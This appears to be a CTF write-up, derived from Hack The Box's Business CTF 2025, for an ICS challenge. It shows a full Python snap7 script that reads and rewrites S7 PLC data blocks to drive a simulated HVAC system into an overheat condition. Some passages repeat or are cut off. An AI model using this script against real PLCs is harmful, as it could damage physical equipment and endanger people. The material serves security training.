# Synopsis (!)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6289751B3956F7A`
> Repository: hackthebox/business-ctf-2025
> Original path: ics/heatplan/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/heatplan/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Heat Plan 09th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Easy

## Concept

Heat Plan 09th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Easy

## Objective

Reproduce the documented solution for Synopsis (!) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic knowledge of S7 read/write operations
- Familiarity with Python and snap7 library
- Understanding of PLC data block manipulations

## Tools

python

## Phases

### analysis: Initial read command

We craft a simple client to connect to the PLC and read the initial states of DB1 through DB5. Each DB has a fixed size of 50 or 100 bytes, so we’ll read the full size to map the layout. Let's assume the DBs have are 50 bytes long. Below is the read function and the result. From the result we can observer all the data those 5 DBs are holding. Our goal is to set FAN:99%, COOL:10%, HEAT:ON, and TARGET-TEMP:50C.

```python
def read(db_num, offset, size):

    try:

        data = client.db_read(db_num, offset, size)

        text = data.decode('utf-8', errors='ignore').rstrip('\x00')

        print(f"<REDACTED_FLAG> [offset {offset}, size {size}]: {text}")

        return text

    except Exception as e:

        print(f"Error reading <REDACTED_FLAG>: {e}")

        return None

read(1, 0, 50)  # DB1
read(2, 0, 50)  # DB2
read(3, 0, 50)  # DB3
read(4, 0, 50)  # DB4
read(5, 0, 50)  # DB5
```

### analysis: Write Attempt

Let’s try writing TARGET-TEMP:50C first, assuming it’s at offset 0 in DB1. If we read the logs from DB4 we can observe that a DB BROKEN error occured.

```python
def write(db_num, offset, value):

    value_bytes = value.encode('utf-8')

    max_size = 50 - offset

    if len(value_bytes) > max_size:

        print(f"Warning: Value '{value}' truncated to {max_size} bytes")

        value_bytes = value_bytes[:max_size]

    

    try:

        client.db_write(db_num, offset, value_bytes)

        print(f"Wrote '{value}' to <REDACTED_FLAG> at offset {offset}")

    except Exception as e:

        print(f"Error writing to <REDACTED_FLAG>: {e}")

# main.....
write(1, 0, "TARGET-TEMP:50C")
```

### analysis: Write Attempt (command 2)

Let’s try writing TARGET-TEMP:50C first, assuming it’s at offset 0 in DB1. If we read the logs from DB4 we can observe that a DB BROKEN error occured.

```python
read(4, 0, 50)

DB4 [offset 0, size 50]: STATE:RUNNING ERR:0 LOG:DB BROKEN
```

### analysis: Testing Unauthorized Writes

Let’s test by modifying SETPOINT in DB1, which isn’t part of our required changes.

```python
write(1, 16, "SETPOINT:23C")
```

### analysis: Mapping Offsets

To proceed, we need precise offsets for each value. From the bound check we can assume that the target temprature can't be larger than the MAX temp so we should modify this field first. MAX:30C (29-35, 7 bytes) TARGET-TEMP:20C (0-14, 15 bytes) DB2: FAN:50% (0-6, 7 bytes). DB3: COOL:75% (8-15, 8 bytes). DB5: HEAT:OFF (0-7, 8 bytes). We can automate the process by writing an exploit script as shown below. The server confirms the overheat condition is met, and the logs are updated. The server now i

```python
print("\nExecuting overheat sequence:")

    write(1, 29, "MAX:65")       

    time.sleep(1)                 

    write(2, 0, "FAN:99%")      

    time.sleep(1)

    write(3, 8, "COOL:10%")       

    time.sleep(1)

    write(5, 0, "HEAT:ON ")      

    time.sleep(1)

    write(1, 0, "TARGET-TEMP:50C")              

    time.sleep(5)
```

**Expected:** shown below.

### analysis: Mapping Offsets (command 2)

To proceed, we need precise offsets for each value. From the bound check we can assume that the target temprature can't be larger than the MAX temp so we should modify this field first. MAX:30C (29-35, 7 bytes) TARGET-TEMP:20C (0-14, 15 bytes) DB2: FAN:50% (0-6, 7 bytes). DB3: COOL:75% (8-15, 8 bytes). DB5: HEAT:OFF (0-7, 8 bytes). We can automate the process by writing an exploit script as shown below. The server confirms the overheat condition is met, and the logs are updated. The server now i

```python
print("\nReading states:")

    read(1, 0, size)  # DB1 full

    read(2, 0, size)  # DB2 full

    read(3, 0, size)  # DB3 full

    read(4, 0, 100)  # DB4 full FLAG :)

    read(5, 0, size)  # DB5 full
```

**Expected:** shown below.

### exploitation: Final Exploit

Here’s the full exploit script that ties it all together:

```python
import snap7

import time

def read(db_num, offset, size):

    try:

        data = client.db_read(db_num, offset, size)

        text = data.decode('utf-8', errors='ignore').rstrip('\x00')

        print(f"<REDACTED_FLAG> [offset {offset}, size {size}]: {text}")

        return text

    except Exception as e:

        print(f"Error reading <REDACTED_FLAG>: {e}")

        return None

def write(db_num, offset, value):

    value_bytes = value.encode('utf-8')

    max_size = 50 - offset

    if len(value_bytes) > max_size:

        print(f"Warning: Value '{value}' truncated to {max_size} bytes")

        value_bytes = value_bytes[:max_size]

    

    try:

        client.db_write(db_num, offset, value_bytes)

        print(f"Wrote '{value}' to <REDACTED_FLAG> at offset {offset}")

    except Exception as e:

        print(f"Error writing to <REDACTED_FLAG>: {e}")

# Connect to VHX-3000 server

client = snap7.client.Client()

try:

    client.connect("{target_ip}", 0, 1, 1338) # IP of the server and port

    if not client.get_connected():

        print("Connection to VHX-3000 failed")

        exit(1)

    print("Connected to VHX-3000 HVAC Server.")

except Exception as e:

    print(f"Connection error: {e}")

    exit(1)

# Exploit sequence

def exploit():

    print("\n=== Exploiting VHX-3000 HVAC System ===")

    size = 50

    print("\nReading initial states:")

    read(1, 0, size)  

    read(2, 0, size)  

    read(3, 0, size)  

    read(4, 0, size)  

    read(5, 0, size)  

    # Step 2: Execute writes in order

    print("\nExecuting overheat sequence:")

    write(1, 29, "MAX:65")       

    time.sleep(1)                 

    write(2, 0, "FAN:99%")      

    time.sleep(1)

    write(3, 8, "COOL:10%")       

    time.sleep(1)

    write(5, 0, "HEAT:ON ")      

    time.sleep(1)

    write(1, 0, "TARGET-TEMP:50C")              

    time.sleep(5)

    print("\nReading states:")

    read(1, 0, size)  # DB1 full

    read(2, 0, size)  # DB2 full

    read(3, 0, size)  # DB3 full

    read(4, 0, 100)  # DB4 full FLAG :)

    read(5, 0, size)  # DB5 full

if __name__ == "__main__":

    exploit()
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `ics/heatplan/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/heatplan/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
